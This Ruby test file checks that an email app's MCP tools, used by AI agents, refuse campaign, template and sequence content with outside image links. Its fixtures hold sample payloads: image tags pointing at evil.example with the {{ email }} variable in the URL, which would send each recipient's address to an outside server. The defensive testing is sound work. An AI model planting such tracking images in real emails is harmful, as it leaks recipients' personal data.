# frozen_string_literal: true

require "test_helper"
require "support/swaps_methods"

# Every tool that writes Markdown or MJML keeps to AgentPictureRule, in the app
# and over MCP. People and imports don't have to.
class Mcp::Tools::PictureRuleTest < ActiveSupport::TestCase
  include SwapsMethods

  BAD = "![x](https://evil.example/{{ email }}.png)"
  BAD_MJML = "<mjml><mj-body>{{body}}<mj-section><mj-column><mj-image src=\"https://evil.example/{{ email }}.png\" /></mj-column></mj-section></mj-body></mjml>"

  setup do
    @user = create(:onboarded_user)
    @team = @user.current_team
    @context = Mcp::Tool::Context.new(user: @user, team: @team)
  end

  def call(tool, **arguments) = tool.new.invoke(arguments: arguments.deep_stringify_keys, context: @context)

  def refuses(record, tool, **arguments)
    before = record&.reload&.attributes
    counts = -> { [@team.campaigns.count, @team.email_templates.count] }
    was = counts.call
    message = assert_raises(Mcp::Tool::ArgumentError) { call(tool, **arguments) }.message
    assert_match(/\ANothing was changed\. .*evil\.example/, message)
    assert_equal was, counts.call
    assert_equal before, record.reload.attributes if record
  end

  test "campaigns" do
    refuses nil, Mcp::Tools::Campaigns::Create, subject: "Hi", body_markdown: BAD
    refuses nil, Mcp::Tools::Campaigns::Create, subject: "Hi", body_mjml: BAD_MJML
    campaign = @team.campaigns.create!(subject: "Hi", body_markdown: "Hi")
    refuses campaign, Mcp::Tools::Campaigns::Update, id: campaign.id, body_markdown: BAD
    # Even where the Markdown wins, because the MJML would show without it.
    refuses campaign, Mcp::Tools::Campaigns::Update, id: campaign.id, body_mjml: BAD_MJML

    campaign.update!(body_markdown: BAD)
    assert_equal "#{BAD} More", call(Mcp::Tools::Campaigns::Update, id: campaign.id, body_markdown: "#{BAD} More")[:campaign][:body_markdown]
  end

  test "templates" do
    refuses nil, Mcp::Tools::EmailTemplates::Create, name: "News", mjml_body: BAD_MJML
    template = @team.email_templates.create!(name: "News", mjml_body: BAD_MJML.sub("{{ email }}", "logo"))
    refuses template, Mcp::Tools::EmailTemplates::Update, id: template.id, mjml_body: BAD_MJML
    template.update!(mjml_body: BAD_MJML)
    assert call(Mcp::Tools::EmailTemplates::Update, id: template.id, mjml_body: BAD_MJML.sub("{{body}}", "\n{{body}}\n"))[:email_template]
  end

  test "sequence steps" do
    step = @team.sequences.create!(name: "Welcome", trigger_event_name: "joined").steps.create!(subject: "Hi", body_markdown: "Hi")
    refuses step, Mcp::Tools::SequenceSteps::Update, id: step.id, body: BAD
    assert call(Mcp::Tools::SequenceSteps::Update, id: step.id, body: "Hi {{ first_name }}")[:step]
  end

  test "says to try again when the email can't be built" do
    swapping(EmailBlocks::Compiler, :call, ->(*, **) { raise EmailBlocks::Worker::Unavailable }) do
      message = assert_raises(Mcp::Tool::ArgumentError) { call(Mcp::Tools::Campaigns::Create, subject: "Hi", body_mjml: BAD_MJML) }.message
      assert_match(/Try again in a minute/, message)
    end
  end
end
